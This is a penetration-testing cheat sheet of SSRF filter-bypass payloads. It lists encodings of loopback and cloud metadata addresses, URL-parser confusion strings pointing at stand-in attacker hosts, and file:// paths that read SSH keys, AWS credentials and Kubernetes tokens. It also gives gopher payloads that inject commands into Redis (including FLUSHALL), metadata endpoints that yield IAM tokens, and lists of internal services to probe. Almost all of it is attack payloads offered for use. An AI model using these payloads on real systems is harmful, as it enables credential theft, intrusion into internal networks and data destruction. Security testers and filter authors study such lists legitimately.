# SSRF IP Filter Bypass Cheatsheet

> 11+ ways to write `127.0.0.1` and `169.254.169.254`. When one is blocked, try the next.

## 127.0.0.1 representations

```
# Standard
127.0.0.1
localhost

# Shorthand (Linux/Mac inet parsing)
127.1
127.0.1
0
127.000.000.001
127.0.0.01
127.0.0.0001

# Decimal
2130706433
0x7f.0.0.1
0177.0.0.1

# Hex
0x7f000001
0x7f.0.0.1
0X7F000001

# Octal
017700000001
0177.0.0.1

# Mixed
0177.0x0.0.0x1
0xc0a80001          # = 192.168.0.1 in hex
0xc0.0xa8.0x00.0x01

# IPv6
[::1]
[0:0:0:0:0:0:0:1]
[::ffff:127.0.0.1]
[::ffff:7f00:1]
[0:0:0:0:0:ffff:7f00:1]
[0000:0000:0000:0000:0000:ffff:127.0.0.1]
[::ffff:0x7f000001]
[::ffff:0177.0.0.1]
[2130706433]        # NOTE: not actually valid IPv6, but some parsers accept

# Loopback aliases
0.0.0.0
0
[::]
[0:0:0:0:0:0:0:0]
[0000:0000:0000:0000:0000:0000:0000:0000]

# URL-encoded
%31%32%37%2e%30%2e%30%2e%31
http%3A%2F%2F127.0.0.1
%6c%6f%63%61%6c%68%6f%73%74

# Double URL-encoded
%2531%2532%2537%252e%2530%252e%2530%252e%2531

# Punycode (rare)
http://xn--127-9da.0.0.1

# Other DNS tricks
http://127.0.0.1.nip.io
http://localtest.me
http://127-0-0-1.nip.io
http://localhost.localdomain
http://lvh.me
```

## AWS metadata (169.254.169.254) representations

```
# Standard
169.254.169.254

# Decimal
2852039166

# Hex
0xA9FEA9FE

# Octal
0251.0376.0251.0376

# Mixed
169.0xFE.169.254
0xa9.0xfe.0xa9.0xfe

# IPv6 form
[::ffff:169.254.169.254]
[::ffff:a9fe:a9fe]
[0:0:0:0:0:ffff:a9fe:a9fe]

# URL-encoded
%31%36%39%2e%32%35%34%2e%31%36%39%2e%32%35%34

# Double URL-encoded
%2531%2536%2539%252e%2532%2535%2534%252e%2531%2536%2539%252e%2532%2535%2534

# Subdomain to attacker DNS that returns 169.254.169.254
http://169-254-169-254.nip.io
http://imds.attacker.com (if attacker's DNS returns 169.254.169.254)

# DNS rebinding (more advanced)
# Use a domain that returns attacker IP first, then 169.254.169.254
# Tool: https://github.com/nccgroup/singularity
```

## URL parser confusion bypasses

Many SSRFs use a URL parser that disagrees with the HTTP client about which is "the host":

```
http://attacker.com#@127.0.0.1/
http://attacker.com@127.0.0.1/
http://127.0.0.1#@attacker.com/
http://127.0.0.1@attacker.com/
http://evil.com\@127.0.0.1/
http://evil.com\\@127.0.0.1/
http://127.0.0.1.evil.com/
http://localhost.evil.com/

# Parser may see "attacker.com" as host but HTTP client connects to 127.0.0.1
http://attacker.com?@127.0.0.1/
http://attacker.com&@127.0.0.1/

# Backslash tricks (some parsers split on \)
http://target.com\@attacker.com/
http://target.com\.attacker.com/

# Port-trick (server matches host before colon)
http://127.0.0.1:80@attacker.com
http://127.0.0.1:80%23@attacker.com
```

## Schemes (when http:// blocked)

```
# File access
file:///etc/passwd
file:///etc/hostname
file:///proc/self/environ        # CRITICAL: env vars include AWS keys often
file:///proc/self/cmdline
file:///proc/self/cwd/
file:///root/.aws/credentials
file:///root/.ssh/id_rsa
file:///home/{user}/.aws/credentials
file:///var/run/secrets/kubernetes.io/serviceaccount/token   # K8s SA token
file://localhost/etc/passwd

# Gopher (command injection into Redis/SMTP/etc.)
gopher://127.0.0.1:6379/_FLUSHALL          # Redis
gopher://127.0.0.1:25/_HELO%20a%0aMAIL    # SMTP
gopher://127.0.0.1:11211/_set foo 0 0 4
gopher://127.0.0.1:9200/_GET /_cluster/state

# Dictionary protocol
dict://127.0.0.1:6379/info
dict://127.0.0.1:11211/stats

# FTP
ftp://127.0.0.1/

# LDAP
ldap://127.0.0.1/

# Java-specific
jar://https://attacker.com/!/
netdoc://127.0.0.1
mailto:nobody@nobody

# Schemes for fingerprinting (often unblocked)
data:text/html,<h1>test</h1>
data:image/svg+xml;base64,...
```

## Cloud provider metadata URLs

```
# AWS (IMDSv1 — easy)
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/{role-name}
http://169.254.169.254/latest/meta-data/instance-id
http://169.254.169.254/latest/user-data
http://169.254.169.254/latest/dynamic/instance-identity/document

# AWS IMDSv2 (requires header — SSRF must allow custom headers)
PUT http://169.254.169.254/latest/api/token
  X-aws-ec2-metadata-token-ttl-seconds: 21600

# GCP (requires Metadata-Flavor: Google header)
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/identity?audience=https://www.google.com
http://169.254.169.254/computeMetadata/v1/

# Azure (requires Metadata: true header)
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/

# DigitalOcean
http://169.254.169.254/metadata/v1/
http://169.254.169.254/metadata/v1/hostname
http://169.254.169.254/metadata/v1.json

# Alibaba Cloud
http://100.100.100.200/latest/meta-data/

# Oracle Cloud
http://192.0.0.192/latest/

# Kubernetes (when inside cluster)
http://kubernetes.default.svc/
http://kubernetes.default.svc/api/v1/namespaces
http://kubernetes.default.svc/api/v1/pods
```

## Internal services often reachable via SSRF

```
http://127.0.0.1:6379/    # Redis
http://127.0.0.1:11211/   # Memcached
http://127.0.0.1:9200/    # Elasticsearch
http://127.0.0.1:5601/    # Kibana
http://127.0.0.1:27017/   # MongoDB
http://127.0.0.1:8500/    # Consul
http://127.0.0.1:2375/    # Docker API
http://127.0.0.1:2376/    # Docker TLS
http://127.0.0.1:4243/    # Docker
http://127.0.0.1:10250/   # Kubelet
http://127.0.0.1:8080/    # generic admin
http://127.0.0.1:8888/    # generic admin
http://127.0.0.1:9090/    # Prometheus
http://127.0.0.1:9091/    # Prometheus push gateway
http://127.0.0.1:3000/    # Grafana
http://127.0.0.1:5984/    # CouchDB
http://127.0.0.1:8086/    # InfluxDB
http://127.0.0.1:7474/    # Neo4j
http://127.0.0.1:15672/   # RabbitMQ Mgmt
http://127.0.0.1:8983/    # Solr
http://127.0.0.1:9300/    # Elasticsearch native transport
http://127.0.0.1:5432/    # Postgres (limited via HTTP)
http://127.0.0.1:3306/    # MySQL (limited)
http://127.0.0.1:6443/    # Kubernetes API
http://127.0.0.1:25/      # SMTP
http://127.0.0.1:21/      # FTP
http://127.0.0.1:22/      # SSH (banner)
http://127.0.0.1/cgi-bin/ # CGI
http://127.0.0.1/server-status   # Apache mod_status
http://127.0.0.1/server-info     # Apache mod_info
http://127.0.0.1/nginx_status
http://127.0.0.1/jolokia/        # JMX over HTTP
http://127.0.0.1/manager/html    # Tomcat manager
http://127.0.0.1/admin/index.html
http://127.0.0.1/_cat/indices    # Elasticsearch
http://127.0.0.1/api/v1/pods     # K8s
```

## Common internal hostnames to try

```
http://localhost/
http://internal/
http://internal-api/
http://api-internal/
http://backend/
http://service/
http://web/
http://app/
http://db/
http://database/
http://mysql/
http://postgres/
http://redis/
http://cache/
http://queue/
http://elasticsearch/
http://etcd/
http://consul/
http://vault/

# Cloud-specific names
http://prod-internal/
http://staging-internal/
http://api-prod-internal/
http://*.svc.cluster.local/     # K8s internal DNS

# Often discoverable from JS or config
http://internal.target.com/
http://prod.target.com/
http://api-int.target.com/
http://backend.target.com/
```

## Anti-SSRF: when nothing works

Some apps strictly validate URL hosts. Bypass paths:

1. **Open redirect chain.** Find an open redirect on whitelisted domain, point at internal.
2. **DNS rebinding.** Your domain returns whitelisted IP first, then internal IP.
3. **TOCTOU.** Race the host check vs the fetch (rare but possible).
4. **Different scheme.** `file://` may not be validated as strictly as `http://`.
5. **HTTP/2 / HTTP/3 differences.** Some validators handle h1 only.

## Tools

```bash
# SSRFmap
git clone https://github.com/swisskyrepo/SSRFmap

# Gopherus (gopher payload generator)
git clone https://github.com/tarunkant/Gopherus

# interactsh (OOB)
interactsh-client -v

# Singularity (DNS rebinding)
git clone https://github.com/nccgroup/singularity
```

## Reference

- https://book.hacktricks.xyz/pentesting-web/ssrf-server-side-request-forgery
- https://swisskyrepo.github.io/PayloadsAllTheThings/Server%20Side%20Request%20Forgery/
- https://highon.coffee/blog/penetration-testing-tools-cheat-sheet/
